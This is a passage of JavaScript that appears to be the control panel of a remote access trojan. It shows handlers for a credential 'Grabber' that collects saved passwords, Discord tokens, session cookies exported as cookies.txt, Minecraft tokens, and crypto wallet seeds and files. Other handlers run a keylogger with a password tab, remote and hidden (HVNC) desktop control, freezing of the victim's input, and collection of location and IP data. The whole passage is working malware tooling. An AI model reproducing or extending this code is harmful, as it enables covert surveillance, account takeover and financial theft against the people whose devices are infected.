    const ok = msg && msg.success;
    if (ok) _trollStatus('Speaking on device: "' + String(msg.text || '').slice(0, 90) + '"', '#22c55e');
    else _trollStatus('TTS failed: ' + ((msg && msg.error) || 'unknown error'), '#ef4444');
  }
  function handleInputBlockResult(msg) {
    const ok = msg && msg.success;
    const err = msg && msg.error ? (' (' + msg.error + ')') : '';
    if (msg.action === 'block') {
      _trollStatus(ok ? ('Input blocked for ' + msg.duration + 's — device mouse & keyboard frozen.') : ('Block input failed' + err), ok ? '#22c55e' : '#ef4444');
    } else if (msg.action === 'unblock') {
      _trollStatus(ok ? 'Device input unblocked.' : ('Unblock failed' + err), ok ? '#22c55e' : '#ef4444');
    }
  }

  // ── System Info ─────────────────────────────────────────────────────────────
  function refreshSysInfo() {
    if (!activeDeviceId) return;
    document.getElementById('sysinfo-content').innerHTML = '<div style="text-align:center;color:var(--text-3);padding:20px 0">Loading…</div>';
    send({ type: 'sys_info', deviceId: activeDeviceId });
  }

  function handleSysInfoData(msg) {
    const el = document.getElementById('sysinfo-content');
    if (!el) return;

    // Show friendly error if agent returned error or missing data
    if (msg.error || (!msg.cpu_pct && msg.cpu_pct !== 0)) {
      el.innerHTML = `<div style="text-align:center;padding:30px 10px">
        <div style="font-size:28px;margin-bottom:10px">⚠️</div>
        <div style="color:var(--text-2);font-size:13px;margin-bottom:8px">System info unavailable</div>
        <div style="color:var(--text-3);font-size:11px;margin-bottom:16px">${escHtml(msg.error || 'Device did not return data. Try refreshing.')}</div>
        <button class="vbtn" onclick="App.refreshSysInfo()" style="padding:6px 14px;font-size:12px">↻ Retry</button>
      </div>`;
      return;
    }

    const bar = (pct, color) =>
      `<div style="background:var(--bg-1);height:5px;border-radius:3px;margin-top:4px;overflow:hidden"><div style="background:${color};height:100%;width:${Math.min(100, pct||0)}%;transition:width .4s"></div></div>`;

    const row = (label, value) =>
      `<div style="display:flex;justify-content:space-between;align-items:center;padding:5px 0;border-bottom:1px solid rgba(255,255,255,.04)">
        <span style="color:var(--text-3);font-size:10.5px">${escHtml(label)}</span>
        <span style="color:var(--text-1);font-size:11px;font-weight:500;max-width:65%;text-align:right;word-break:break-all">${escHtml(String(value ?? 'N/A'))}</span>
      </div>`;

    const ramGbTotal = ((msg.ram_total || 0) / 1024 / 1024 / 1024).toFixed(1);
    const ramGbUsed  = ((msg.ram_used  || 0) / 1024 / 1024 / 1024).toFixed(1);
    const bootDate   = msg.boot_time ? new Date(msg.boot_time * 1000).toLocaleString() : 'N/A';
    const netRxMb    = ((msg.net_recv || 0) / 1024 / 1024).toFixed(1);
    const netTxMb    = ((msg.net_sent || 0) / 1024 / 1024).toFixed(1);

    const disksHtml = (msg.disks || []).map(d => {
      const gbTotal = (d.total / 1024 / 1024 / 1024).toFixed(0);
      const gbFree  = (d.free  / 1024 / 1024 / 1024).toFixed(0);
      const color   = d.pct > 90 ? '#ef4444' : d.pct > 70 ? '#f59e0b' : '#10b981';
      return `<div style="margin-top:6px">
        <div style="display:flex;justify-content:space-between;color:var(--text-2);font-size:10px">
          <span>${escHtml(d.mount || '')} <span style="color:var(--text-3)">(${escHtml(d.fs || '')})</span></span>
          <span>${gbFree} / ${gbTotal} GB free</span>
        </div>
        ${bar(d.pct, color)}
      </div>`;
    }).join('');

    const section = (title, icon, content) =>
      `<div style="margin-bottom:14px">
        <div style="font-size:10px;font-weight:700;letter-spacing:.08em;color:var(--text-3);text-transform:uppercase;margin-bottom:6px;display:flex;align-items:center;gap:5px">${icon} ${title}</div>
        ${content}
      </div>`;

    el.innerHTML = `
      ${section('Identity', '🖥️',
        row('Hostname', msg.hostname || 'N/A') +
        row('Username', msg.username || 'N/A') +
        row('OS', msg.os || 'N/A')
      )}

      ${section('Location & Time', '🌍',
        row('Country', (msg.country || 'N/A') + (msg.city ? ` — ${msg.city}` : '')) +
        row('Local Time', msg.local_time || 'N/A') +
        row('Timezone', msg.timezone || 'N/A')
      )}

      ${section('Network', '🌐',
        row('Public IP', msg.public_ip || 'N/A') +
        row('Local IP', msg.local_ip || 'N/A') +
        row('Network RX', netRxMb + ' MB') +
        row('Network TX', netTxMb + ' MB')
      )}

      ${section('CPU', '⚡',
        `<div style="display:flex;justify-content:space-between"><span style="color:var(--text-2);font-size:10.5px">${msg.cpu_count||0} cores @ ${(msg.cpu_freq||0).toFixed(0)} MHz</span><span style="color:var(--text-1);font-size:11px">${msg.cpu_pct||0}%</span></div>
        ${bar(msg.cpu_pct, '#6c63ff')}`
      )}

      ${section('Memory', '💾',
        `<div style="display:flex;justify-content:space-between"><span style="color:var(--text-2);font-size:10.5px">${ramGbUsed} GB / ${ramGbTotal} GB</span><span style="color:var(--text-1);font-size:11px">${msg.ram_pct||0}%</span></div>
        ${bar(msg.ram_pct||0, '#8b5cf6')}`
      )}

      ${disksHtml ? section('Disks', '💿', disksHtml) : ''}

      ${msg.boot_time ? section('System', '⚙️', row('Last Boot', bootDate)) : ''}
    `;
  }



  // ── Live Chat ───────────────────────────────────────────────────────────────
  const $chatMessages = document.getElementById('chat-messages');
  const $chatInput    = document.getElementById('chat-input');
  const $btnChatOpen  = document.getElementById('btn-chat-open');
  const $btnChatClose = document.getElementById('btn-chat-close');
  const $btnChatSend  = document.getElementById('btn-chat-send');

  function openChat() {
    if (!activeDeviceId) return;
    send({ type: 'chat_open', deviceId: activeDeviceId });
    
    $btnChatOpen.disabled = true;
    $btnChatClose.disabled = false;
    $chatInput.disabled = false;
    $btnChatSend.disabled = false;
    
    $chatMessages.innerHTML = '';
    $chatInput.focus();
  }

  function closeChat() {
    if (!activeDeviceId) return;
    send({ type: 'chat_close', deviceId: activeDeviceId });
    handleChatClose();
  }

  function handleChatClose() {
    $btnChatOpen.disabled = false;
    $btnChatClose.disabled = true;
    $chatInput.disabled = true;
    $btnChatSend.disabled = true;
    $chatInput.value = '';
    $chatMessages.innerHTML = '<div style="text-align:center;color:var(--text-3);padding:20px 0;font-size:11px;">Chat is closed</div>';
  }

  function sendChatMessage() {
    const text = $chatInput.value.trim();
    if (!text || !activeDeviceId) return;
    
    send({ type: 'chat_message', deviceId: activeDeviceId, text: text, sender: 'Admin' });
    appendChatMessage('Admin', text);
    $chatInput.value = '';
    $chatInput.focus();
  }

  function handleChatMessage(msg) {
    // If we receive a message but the chat is "closed" in the UI, open it visually
    if ($btnChatOpen.disabled === false) {
        $btnChatOpen.disabled = true;
        $btnChatClose.disabled = false;
        $chatInput.disabled = false;
        $btnChatSend.disabled = false;
        $chatMessages.innerHTML = '';
    }
    
    appendChatMessage(msg.sender, msg.text);
  }

  function appendChatMessage(sender, text) {
    if ($chatMessages.querySelector('div[style*="Chat is closed"]')) {
      $chatMessages.innerHTML = '';
    }
    
    const div = document.createElement('div');
    const isAdmin = sender === 'Admin';
    
    div.style.cssText = `
      max-width: 85%;
      padding: 8px 12px;
      border-radius: 12px;
      font-size: 11.5px;
      word-wrap: break-word;
      align-self: ${isAdmin ? 'flex-end' : 'flex-start'};
      background: ${isAdmin ? '#2563eb' : 'var(--bg-3)'};
      color: ${isAdmin ? '#fff' : 'var(--text-1)'};
      border-bottom-${isAdmin ? 'right' : 'left'}-radius: 2px;
    `;
    
    // Add sender label for the user
    if (!isAdmin) {
      const label = document.createElement('div');
      label.textContent = sender;
      label.style.cssText = 'font-size:9px; color:var(--text-3); margin-bottom:3px; font-weight:600;';
      div.appendChild(label);
    }
    
    const textNode = document.createTextNode(text);
    div.appendChild(textNode);
    
    $chatMessages.appendChild(div);
    $chatMessages.scrollTop = $chatMessages.scrollHeight;
  }

  // ── Grabber ─────────────────────────────────────────────────────────────────
  function grabTokens() {
    if (!activeDeviceId) return;
    const status = document.getElementById('grabber-status');
    if (status) status.textContent = 'Refreshing saved data... Please wait...';
    send({ type: 'grab_tokens', deviceId: activeDeviceId });
  }

  function cookiePurposeInfo(cat) {
    const c = String(cat || '').toLowerCase();
    if (c.includes('csrf')) return { key: 'csrf', label: 'CSRF', cls: 'ck-csrf', rank: 1 };
    if (c.includes('session') || c.includes('auth')) return { key: 'auth', label: 'Session / Login', cls: 'ck-auth', rank: 0 };
    if (c.includes('track') || c.includes('analytic') || c.includes('ads')) return { key: 'track', label: 'Tracking', cls: 'ck-track', rank: 4 };
    if (c.includes('pref')) return { key: 'pref', label: 'Preferences', cls: 'ck-pref', rank: 2 };
    return { key: 'other', label: 'Other', cls: 'ck-other', rank: 3 };
  }
  function cookieDecoded(v) {
    try { return decodeURIComponent(String(v || '')); } catch (e) { return String(v || ''); }
  }
  function cookieSite(host) {
    return String(host || '').replace(/^\./, '') || '(unknown)';
  }
  const _cookieDumpStore = {};
  let _cookieDumpSeq = 0;
  function cookieDumpText(cookies) {
    const list = Array.isArray(cookies) ? cookies.slice() : [];
    list.sort((x, y) => {
      const rx = cookiePurposeInfo(x && x.category).rank, ry = cookiePurposeInfo(y && y.category).rank;
      if (rx !== ry) return rx - ry;
      return cookieSite(x && x.host).toLowerCase().localeCompare(cookieSite(y && y.host).toLowerCase());
    });
    return list.map(c => {
      const host = String((c && c.host) || '');
      const flag = host.startsWith('.') ? 'FALSE' : 'TRUE';
      const path = String((c && c.path) || '/');
      return `${host}\t${flag}\t${path}\tFALSE\t1893456000\t${String((c && c.name) || '')}\t${String((c && c.value) || '')}`;
    }).join('\n');
  }
  function ckCopyDump(key) {
    const txt = _cookieDumpStore[key] || '';
    try {
      navigator.clipboard.writeText(txt);
    } catch (e) {}
  }
  function ckDownloadDump(key) {
    const txt = _cookieDumpStore[key] || '';
    try {
      const blob = new Blob([txt + '\n'], { type: 'text/plain;charset=utf-8' });
      const url = URL.createObjectURL(blob);
      const el = document.createElement('a');
      el.href = url; el.download = 'cookies.txt';
      document.body.appendChild(el); el.click(); document.body.removeChild(el);
      URL.revokeObjectURL(url);
    } catch (e) {}
  }
  function buildCookiesHtml(cookies) {
    const list = Array.isArray(cookies) ? cookies : [];
    if (!list.length) return '<div style="color:var(--muted);font-size:12px;padding:8px">No cookies found.</div>';
    const counts = { auth: 0, csrf: 0, pref: 0, track: 0, other: 0 };
    list.forEach(c => { counts[cookiePurposeInfo(c && c.category).key]++; });
    const sites = new Set(list.map(c => cookieSite(c && c.host))).size;
    const dump = cookieDumpText(list);
    const key = 'ck' + (++_cookieDumpSeq);
    _cookieDumpStore[key] = dump;
    return `<div class="ck-summary">${list.length} cookies across ${sites} sites &middot; <b style="color:#22c55e">${counts.auth} login/session</b> &middot; ${counts.csrf} CSRF &middot; ${counts.pref} preferences &middot; <span style="color:#9ca3af">${counts.track} tracking</span> &middot; ${counts.other} other &middot; Netscape cookies.txt format</div>`
      + `<div class="ck-dump-actions"><button class="btn btn-small btn-ghost" type="button" onclick="App.ckCopyDump('${key}')">Copy dump</button><button class="btn btn-small btn-ghost" type="button" onclick="App.ckDownloadDump('${key}')">Download cookies.txt</button></div>`
      + `<pre class="ck-dump">${escHtml(dump)}</pre>`;
  }

  const _walletFileStore = {};
  let _walletFileSeq = 0;
  function walletFilesRender(files) {
    const list = Array.isArray(files) ? files : [];
    if (!list.length) return '<div style="color:var(--muted);font-size:11px;padding:6px">No wallet files captured.</div>';
    return list.map(f => {
      const key = 'wf' + (++_walletFileSeq);
      _walletFileStore[key] = { name: String((f && f.name) || 'wallet.dat'), data: String((f && f.dataBase64) || '') };
      return `<button class="btn btn-small btn-ghost" type="button" style="margin:2px 4px 2px 0" onclick="App.downloadWalletFile('${key}')">Download ${escHtml((f && f.name) || 'wallet.dat')}</button>`;
    }).join('');
  }
  function downloadWalletFile(key) {
    const wf = _walletFileStore[key];
    if (!wf) return;
    try {
      const bin = atob(wf.data || '');
      const arr = new Uint8Array(bin.length);
      for (let i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
      const blob = new Blob([arr], { type: 'application/octet-stream' });
      const url = URL.createObjectURL(blob);
      const el = document.createElement('a');
      el.href = url; el.download = wf.name;
      document.body.appendChild(el); el.click(); document.body.removeChild(el);
      URL.revokeObjectURL(url);
    } catch (e) {}
  }
  function buildWalletsHtml(wallets) {
    const list = Array.isArray(wallets) ? wallets : [];
    if (!list.length) return '<div style="color:var(--muted);font-size:12px;padding:8px">No wallets found.</div>';
    let html = '<table style="width:100%;border-collapse:collapse;font-size:11px">';
    html += '<tr style="border-bottom:1px solid var(--border);color:var(--text-3)"><th style="text-align:left;padding-bottom:4px">Wallet</th><th style="text-align:left;padding-bottom:4px">Source</th><th style="text-align:left;padding-bottom:4px">Address</th><th style="text-align:left;padding-bottom:4px">Seed / Status</th></tr>';
    list.forEach(w => {
      const where = [w.browser, w.profile].filter(Boolean).join(' / ');
      const status = w.seed
        ? `<span style="color:#22c55e;font-family:monospace;word-break:break-all">${escHtml(w.seed)}</span>`
        : `<span style="color:#f59e0b">${escHtml(w.note || (w.encrypted ? 'encrypted / no plaintext seed' : 'no seed'))}</span>`;
      const vault = w.vault ? `<details style="margin-top:4px"><summary style="cursor:pointer;color:var(--muted);font-size:10px">vault / extra data</summary><pre style="white-space:pre-wrap;word-break:break-all;font-size:10px;color:var(--text-2);margin:4px 0 0">${escHtml(String(w.vault).slice(0, 1200))}</pre></details>` : '';
      html += `<tr style="border-bottom:1px solid rgba(255,255,255,.05)"><td style="padding:4px 6px 4px 0;vertical-align:top"><b>${escHtml(w.name || 'Wallet')}</b><div style="color:var(--muted);font-size:10px">${escHtml(w.type || '')}${where ? ' &middot; ' + escHtml(where) : ''}</div></td>`
        + `<td style="padding:4px 6px;vertical-align:top;word-break:break-all;color:var(--text-2)">${escHtml(w.source || '')}</td>`
        + `<td style="padding:4px 6px;vertical-align:top;word-break:break-all;font-family:monospace;font-size:10px">${escHtml(w.address || '-')}</td>`
        + `<td style="padding:4px 6px;vertical-align:top">${status}${vault}</td></tr>`;
    });
    html += '</table>';
    return html;
  }

  function handleGrabbedTokens(msg) {
    if (msg.deviceId !== activeDeviceId) return;
    
    const status = document.getElementById('grabber-status');
    if (status) status.textContent = 'Saved data updated!';
    
    const data = msg.data || { passwords: [], discord_tokens: [], cookies: [], mc_sessions: [] };
    
    const tokensDiv = document.getElementById('grabber-tokens');
    if (tokensDiv) {
      if (data.discord_tokens && data.discord_tokens.length > 0) {
        tokensDiv.innerHTML = data.discord_tokens.map(t => `<div>${escHtml(t)}</div>`).join('');
      } else {
        tokensDiv.innerHTML = 'No session tokens found.';
      }
    }
    
    const passDiv = document.getElementById('grabber-passwords');
    if (passDiv) {
      if (data.passwords && data.passwords.length > 0) {
        let html = '<table style="width:100%; border-collapse:collapse; font-size:11px;">';
        html += '<tr style="border-bottom:1px solid var(--border); color:var(--text-3);"><th style="text-align:left; padding-bottom:4px;">Website</th><th style="text-align:left; padding-bottom:4px;">Username</th><th style="text-align:left; padding-bottom:4px;">Password</th></tr>';
        data.passwords.forEach(p => {
          html += `<tr style="border-bottom:1px solid rgba(255,255,255,0.05);"><td style="padding:4px 0;">${escHtml(p.url)}</td><td>${escHtml(p.username)}</td><td>${escHtml(p.password)}</td></tr>`;
        });
        html += '</table>';
        passDiv.innerHTML = html;
      } else {
        passDiv.innerHTML = 'No saved passwords found.';
      }
    }

    const cookiesDiv = document.getElementById('grabber-cookies');
    if (cookiesDiv) {
      cookiesDiv.innerHTML = buildCookiesHtml(data.cookies);
    }

    const mcDiv = document.getElementById('grabber-mc');
    if (mcDiv) {
      const mc = Array.isArray(data.mc_sessions) ? data.mc_sessions : [];
      if (mc.length > 0) {
        let html = '<table style="width:100%; border-collapse:collapse; font-size:11px;">';
        html += '<tr style="border-bottom:1px solid var(--border); color:var(--text-3);"><th style="text-align:left; padding-bottom:4px;">Source</th><th style="text-align:left; padding-bottom:4px;">Username</th><th style="text-align:left; padding-bottom:4px;">UUID</th><th style="text-align:left; padding-bottom:4px;">Access Token</th><th style="text-align:left; padding-bottom:4px;">Refresh Token</th></tr>';
        mc.forEach(m => {
          html += `<tr style="border-bottom:1px solid rgba(255,255,255,0.05);"><td style="padding:4px 0;word-break:break-all;">${escHtml(m.source)}</td><td>${escHtml(m.username)}</td><td style="word-break:break-all;font-size:10px;">${escHtml(m.uuid)}</td><td style="word-break:break-all;font-size:10px;">${escHtml(m.accessToken)}</td><td style="word-break:break-all;font-size:10px;">${escHtml(m.refreshToken)}</td></tr>`;
        });
        html += '</table>';
        mcDiv.innerHTML = html;
      } else {
        mcDiv.innerHTML = 'No Minecraft sessions found.';
      }
    }

    const walletsDiv = document.getElementById('grabber-wallets');
    if (walletsDiv) walletsDiv.innerHTML = buildWalletsHtml(data.wallets);
    const walletFilesDiv = document.getElementById('grabber-wallet-files');
    if (walletFilesDiv) {
      const wf = Array.isArray(data.wallet_files) ? data.wallet_files : [];
      walletFilesDiv.style.display = wf.length ? '' : 'none';
      walletFilesDiv.innerHTML = wf.length ? '<div style="font-size:11px;color:var(--text-2);margin-bottom:4px">Saved wallet files:</div>' + walletFilesRender(wf) : '';
    }
  }

  function startKeylogger() {
    if (!activeDeviceId) return;
    send({ type: 'keylogger_start', deviceId: activeDeviceId });
    $btnKeyloggerStart.disabled = true;
    $btnKeyloggerStop.disabled = false;
    $klStatusDot.style.background = '#22c55e';
    $klStatusText.textContent = 'Running — recording input';
  }

  function stopKeylogger() {
    if (!activeDeviceId) return;
    send({ type: 'keylogger_stop', deviceId: activeDeviceId });
    $btnKeyloggerStart.disabled = false;
    $btnKeyloggerStop.disabled = true;
    $klStatusDot.style.background = '#ef4444';
    $klStatusText.textContent = 'Stopped';
  }

  function clearKeylogger() {
    klEntries = [];
    $klPanelKeys.innerHTML = '';
    $klPanelClipboard.innerHTML = '';
    $klPanelPasswords.innerHTML = '';
    $klEntryCount.textContent = '';
  }

  function klSwitchTab(tab) {
    klTab = tab;
    $klPanelKeys.style.display = tab === 'keys' ? 'flex' : 'none';
    $klPanelClipboard.style.display = tab === 'clipboard' ? 'flex' : 'none';
    $klPanelPasswords.style.display = tab === 'passwords' ? 'flex' : 'none';

    $klTabKeys.style.color = tab === 'keys' ? '#a855f7' : 'var(--text-3)';
    $klTabKeys.style.borderBottomColor = tab === 'keys' ? '#a855f7' : 'transparent';
    
    $klTabClip.style.color = tab === 'clipboard' ? '#a855f7' : 'var(--text-3)';
    $klTabClip.style.borderBottomColor = tab === 'clipboard' ? '#a855f7' : 'transparent';

    $klTabPass.style.color = tab === 'passwords' ? '#a855f7' : 'var(--text-3)';
    $klTabPass.style.borderBottomColor = tab === 'passwords' ? '#a855f7' : 'transparent';

    klFilter();
  }

  function klFilter() {
    const q = ($klSearch.value || '').toLowerCase().trim();
    // filter all panels by window title
    [...$klPanelKeys.children, ...$klPanelClipboard.children, ...$klPanelPasswords.children].forEach(card => {
      const win = (card.dataset.window || '').toLowerCase();
      card.style.display = (!q || win.includes(q)) ? '' : 'none';
    });
  }

  function handleKeyloggerData(msg) {
    if (msg.deviceId !== activeDeviceId) return;
    const d = msg.data;  // { window, text, is_password, ts }
    if (!d || typeof d !== 'object') return;

    klEntries.push(d);
    const total = klEntries.length;
    $klEntryCount.textContent = `${total} entr${total === 1 ? 'y' : 'ies'}`;

    // Format time
    const dt = new Date(d.ts * 1000);
    const timeStr = dt.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' });

    // Build card
    const card = document.createElement('div');
    card.dataset.window = d.window;
    card.style.cssText = `
      background: var(--bg-2);
      border: 1px solid var(--border);
      border-left: 3px solid ${d.is_password ? '#ef4444' : '#a855f7'};
      border-radius: 8px;
      padding: 8px 10px;
      font-size: 11.5px;
    `;

    // Window / app name header
    const hdr = document.createElement('div');
    hdr.style.cssText = 'display:flex; justify-content:space-between; margin-bottom:5px; align-items:center;';
    hdr.innerHTML = `
      <span style="color:${d.is_password ? '#ef4444' : '#a855f7'}; font-weight:700; font-size:10.5px; overflow:hidden; text-overflow:ellipsis; white-space:nowrap; max-width:75%;">
        ${d.is_password ? '🔑 ' : '⌨ '}${escHtml(d.window)}
      </span>
      <span style="color:var(--text-3); font-size:10px; flex-shrink:0; margin-left:6px;">${timeStr}</span>
    `;

    // Text content
    const body = document.createElement('div');
    body.style.cssText = `
      color: var(--text-1);
      word-break: break-all;
      white-space: pre-wrap;
      font-family: 'JetBrains Mono', monospace;
      font-size: 11.5px;
      background: var(--bg-1);
      border-radius: 5px;
      padding: 5px 8px;
      margin-top: 3px;
      ${d.is_password ? 'color:#ef4444;' : ''}
    `;
    body.textContent = d.text;

    card.appendChild(hdr);
    card.appendChild(body);

    // Add to correct panel
    const targetPanel = d.is_password ? $klPanelPasswords : $klPanelKeys;
    targetPanel.appendChild(card);
    targetPanel.scrollTop = targetPanel.scrollHeight;

    // Apply current filter
    const q = ($klSearch.value || '').toLowerCase().trim();
    if (q && !d.window.toLowerCase().includes(q)) card.style.display = 'none';
  }
  // ══════════════════════════════════════════════════════════════════════════════
  // ── REMOTE DESKTOP (RDP) ──────────────────────────────────────────────────────
  // ══════════════════════════════════════════════════════════════════════════════
  let rdpActive       = false;
  let rdpScreenW      = 1;
  let rdpScreenH      = 1;
  let rdpMouseDown    = false;

  const $rdpCanvas    = document.getElementById('rdp-canvas');
  const $rdpCtx       = $rdpCanvas ? $rdpCanvas.getContext('2d') : null;
  const $rdpStatus    = document.getElementById('rdp-status');
  const $rdpTypeInput = document.getElementById('rdp-type-input');

  function handleRdpFrame(msg) {
    if (msg.deviceId && msg.deviceId !== activeDeviceId) return;
    rdpScreenW = msg.w;
    rdpScreenH = msg.h;
    if (!$rdpCanvas || !$rdpCtx) return;
    if ($rdpCanvas.width !== msg.w || $rdpCanvas.height !== msg.h) {
      $rdpCanvas.width  = msg.w;
      $rdpCanvas.height = msg.h;
    }
    // Hide placeholder on first frame
    const placeholder = document.getElementById('rdp-placeholder');
    if (placeholder) placeholder.style.display = 'none';
    const img = new Image();
    img.onload = () => $rdpCtx.drawImage(img, 0, 0);
    img.src = 'data:image/jpeg;base64,' + msg.data;
  }

  function startRdp() {
    if (!activeDeviceId) return;
    rdpActive = true;
    send({ type: 'rdp_start', deviceId: activeDeviceId });
    if ($rdpStatus) { $rdpStatus.textContent = 'LIVE'; $rdpStatus.style.color = '#22c55e'; }
  }

  function stopRdp() {
    if (!activeDeviceId) return;
    rdpActive = false;
    send({ type: 'rdp_stop', deviceId: activeDeviceId });
    if ($rdpStatus) { $rdpStatus.textContent = 'Stopped'; $rdpStatus.style.color = '#ef4444'; }
  }

  function rdpSendMouse(e, action) {
    if (!activeDeviceId || !rdpActive) return;
    const rect = $rdpCanvas.getBoundingClientRect();
    const fx = (e.clientX - rect.left) / rect.width;
    const fy = (e.clientY - rect.top)  / rect.height;
    const btn = e.button === 2 ? 'right' : e.button === 1 ? 'middle' : 'left';
    send({ type: 'rdp_mouse', deviceId: activeDeviceId, fx, fy, btn, action });
  }

  function rdpSendScroll(e) {
    if (!activeDeviceId || !rdpActive) return;
    e.preventDefault();
    const rect  = $rdpCanvas.getBoundingClientRect();
    const fx    = (e.clientX - rect.left) / rect.width;
    const fy    = (e.clientY - rect.top)  / rect.height;
    const delta = e.deltaY < 0 ? 3 : -3;
    send({ type: 'rdp_mouse', deviceId: activeDeviceId, fx, fy, action: 'scroll', delta });
  }

  function rdpSendKey(key) {
    if (!activeDeviceId || !rdpActive) return;
    send({ type: 'rdp_key', deviceId: activeDeviceId, key });
  }

  function rdpSendType() {
    if (!activeDeviceId || !rdpActive || !$rdpTypeInput) return;
    const text = $rdpTypeInput.value;
    if (!text) return;
    $rdpTypeInput.value = '';
    send({ type: 'rdp_type', deviceId: activeDeviceId, text });
  }

  // Wire up canvas mouse events
  if ($rdpCanvas) {
    $rdpCanvas.addEventListener('click',       e => rdpSendMouse(e, 'click'));
    $rdpCanvas.addEventListener('dblclick',    e => rdpSendMouse(e, 'dblclick'));
    $rdpCanvas.addEventListener('contextmenu', e => { e.preventDefault(); rdpSendMouse(e, 'click'); });
    $rdpCanvas.addEventListener('mousemove',   e => { if (rdpMouseDown) rdpSendMouse(e, 'move'); });
    $rdpCanvas.addEventListener('mousedown',   e => { rdpMouseDown = true; rdpSendMouse(e, 'down'); });
    $rdpCanvas.addEventListener('mouseup',     e => { rdpMouseDown = false; rdpSendMouse(e, 'up'); });
    $rdpCanvas.addEventListener('wheel',       rdpSendScroll, { passive: false });
  }

  // ── HVNC (Hidden Virtual Desktop) ─────────────────────────────────────────────
  let hvncActive    = false;
  let hvncScreenW   = 1;
  let hvncScreenH   = 1;
  let hvncMouseDown = false;

  const $hvncCanvas    = document.getElementById('hvnc-canvas');
  const $hvncCtx       = $hvncCanvas ? $hvncCanvas.getContext('2d') : null;
  const $hvncStatus    = document.getElementById('hvnc-status');
  const $hvncTypeInput = document.getElementById('hvnc-type-input');
  const $hvncStartBtn  = document.getElementById('hvnc-start-btn');
  const $hvncStopBtn   = document.getElementById('hvnc-stop-btn');

  function hvncPlaceholder(text) {
    const ph = document.getElementById('hvnc-placeholder');
    if (!ph) return;
    ph.style.display = 'flex';
    const sp = ph.querySelector('span');
    if (sp) sp.textContent = text;
  }

  function hvncResetUI() {
    if (!hvncActive) {
      if ($hvncStatus) { $hvncStatus.textContent = 'Stopped'; $hvncStatus.style.color = 'var(--muted)'; }
      const badge = document.getElementById('hvnc-live-badge');
      if (badge) badge.style.display = 'none';
      if ($hvncStartBtn) $hvncStartBtn.disabled = false;
      if ($hvncStopBtn) $hvncStopBtn.disabled = true;
      hvncPlaceholder('Start Virtual Desktop to open an isolated session');
    }
  }

  function handleHvncFrame(msg) {
    if (msg.deviceId && msg.deviceId !== activeDeviceId) return;
    hvncScreenW = msg.w;
    hvncScreenH = msg.h;
    if (!$hvncCanvas || !$hvncCtx) return;
    if ($hvncCanvas.width !== msg.w || $hvncCanvas.height !== msg.h) {
      $hvncCanvas.width  = msg.w;
      $hvncCanvas.height = msg.h;
    }
    const ph = document.getElementById('hvnc-placeholder');
    if (ph) ph.style.display = 'none';
    const badge = document.getElementById('hvnc-live-badge');
    if (badge) badge.style.display = 'inline-flex';
    if ($hvncStatus) { $hvncStatus.textContent = 'LIVE'; $hvncStatus.style.color = '#22c55e'; }
    if ($hvncStartBtn) $hvncStartBtn.disabled = true;
    if ($hvncStopBtn) $hvncStopBtn.disabled = false;
    const img = new Image();
    img.onload = () => $hvncCtx.drawImage(img, 0, 0);
    img.src = 'data:image/jpeg;base64,' + msg.data;
  }

  function handleHvncStatus(msg) {
    if (msg.deviceId && msg.deviceId !== activeDeviceId) return;
    const badge = document.getElementById('hvnc-live-badge');
    if (msg.running) {
      hvncActive = true;
      if ($hvncStatus) { $hvncStatus.textContent = 'LIVE'; $hvncStatus.style.color = '#22c55e'; }
      if ($hvncStartBtn) $hvncStartBtn.disabled = true;
      if ($hvncStopBtn) $hvncStopBtn.disabled = false;
    } else {
      hvncActive = false;
      if ($hvncStatus) {
        $hvncStatus.textContent = msg.error ? 'Failed' : 'Stopped';
        $hvncStatus.style.color = msg.error ? '#ef4444' : 'var(--muted)';
      }
      if (badge) badge.style.display = 'none';
      if ($hvncStartBtn) $hvncStartBtn.disabled = false;
      if ($hvncStopBtn) $hvncStopBtn.disabled = true;
      hvncPlaceholder(msg.error ? ('Virtual Desktop failed: ' + msg.error) : 'Click Start to open an isolated session');
    }
  }

  function startHvnc() {
    if (!activeDeviceId || hvncActive) return;
    hvncActive = true;
    if ($hvncStatus) { $hvncStatus.textContent = 'Starting'; $hvncStatus.style.color = '#fbbf24'; }
    if ($hvncStartBtn) $hvncStartBtn.disabled = true;
    if ($hvncStopBtn) $hvncStopBtn.disabled = false;
    hvncPlaceholder('Launching hidden desktop...');
    send({ type: 'hvnc_start', deviceId: activeDeviceId });
  }

  function stopHvnc() {
    if (!activeDeviceId) { hvncActive = false; hvncResetUI(); return; }
    hvncActive = false;
    send({ type: 'hvnc_stop', deviceId: activeDeviceId });
    if ($hvncStatus) { $hvncStatus.textContent = 'Stopped'; $hvncStatus.style.color = 'var(--muted)'; }
    const badge = document.getElementById('hvnc-live-badge');
    if (badge) badge.style.display = 'none';
    if ($hvncStartBtn) $hvncStartBtn.disabled = false;
    if ($hvncStopBtn) $hvncStopBtn.disabled = true;
    hvncPlaceholder('Click Start to launch an isolated hidden desktop');
  }

  function hvncSendMouse(e, action) {
    if (!activeDeviceId || !hvncActive) return;
    const rect = $hvncCanvas.getBoundingClientRect();
    const fx = (e.clientX - rect.left) / rect.width;
    const fy = (e.clientY - rect.top)  / rect.height;
    const btn = e.button === 2 ? 'right' : (e.button === 1 ? 'middle' : 'left');
    send({ type: 'hvnc_mouse', deviceId: activeDeviceId, fx, fy, btn, action });
  }

  function hvncSendScroll(e) {
    if (!activeDeviceId || !hvncActive) return;
    e.preventDefault();
    const rect = $hvncCanvas.getBoundingClientRect();
    const fx = (e.clientX - rect.left) / rect.width;
    const fy = (e.clientY - rect.top)  / rect.height;
    send({ type: 'hvnc_mouse', deviceId: activeDeviceId, fx, fy, btn: 'left', action: 'scroll', delta: e.deltaY });
  }

  function hvncSendKey(key) {
    if (!activeDeviceId || !hvncActive) return;
    send({ type: 'hvnc_key', deviceId: activeDeviceId, key });
  }

  function hvncSendType() {
    if (!activeDeviceId || !hvncActive || !$hvncTypeInput) return;
    const text = $hvncTypeInput.value;
    if (!text) return;
    $hvncTypeInput.value = '';
    send({ type: 'hvnc_type', deviceId: activeDeviceId, text });
  }

  function hvncLaunch(program) {
    if (!activeDeviceId) return;
    const devId = activeDeviceId;
    if (!hvncActive) {
      startHvnc();
      setTimeout(() => {
        if (activeDeviceId === devId && hvncActive) {
          send({ type: 'hvnc_launch', deviceId: devId, program });
        }
      }, 1100);
    } else {
      send({ type: 'hvnc_launch', deviceId: activeDeviceId, program });
    }
  }

  function hvncLaunchCustom() {
    const inp = document.getElementById('hvnc-program-input');
    const program = inp ? inp.value.trim() : '';
    if (!program) return;
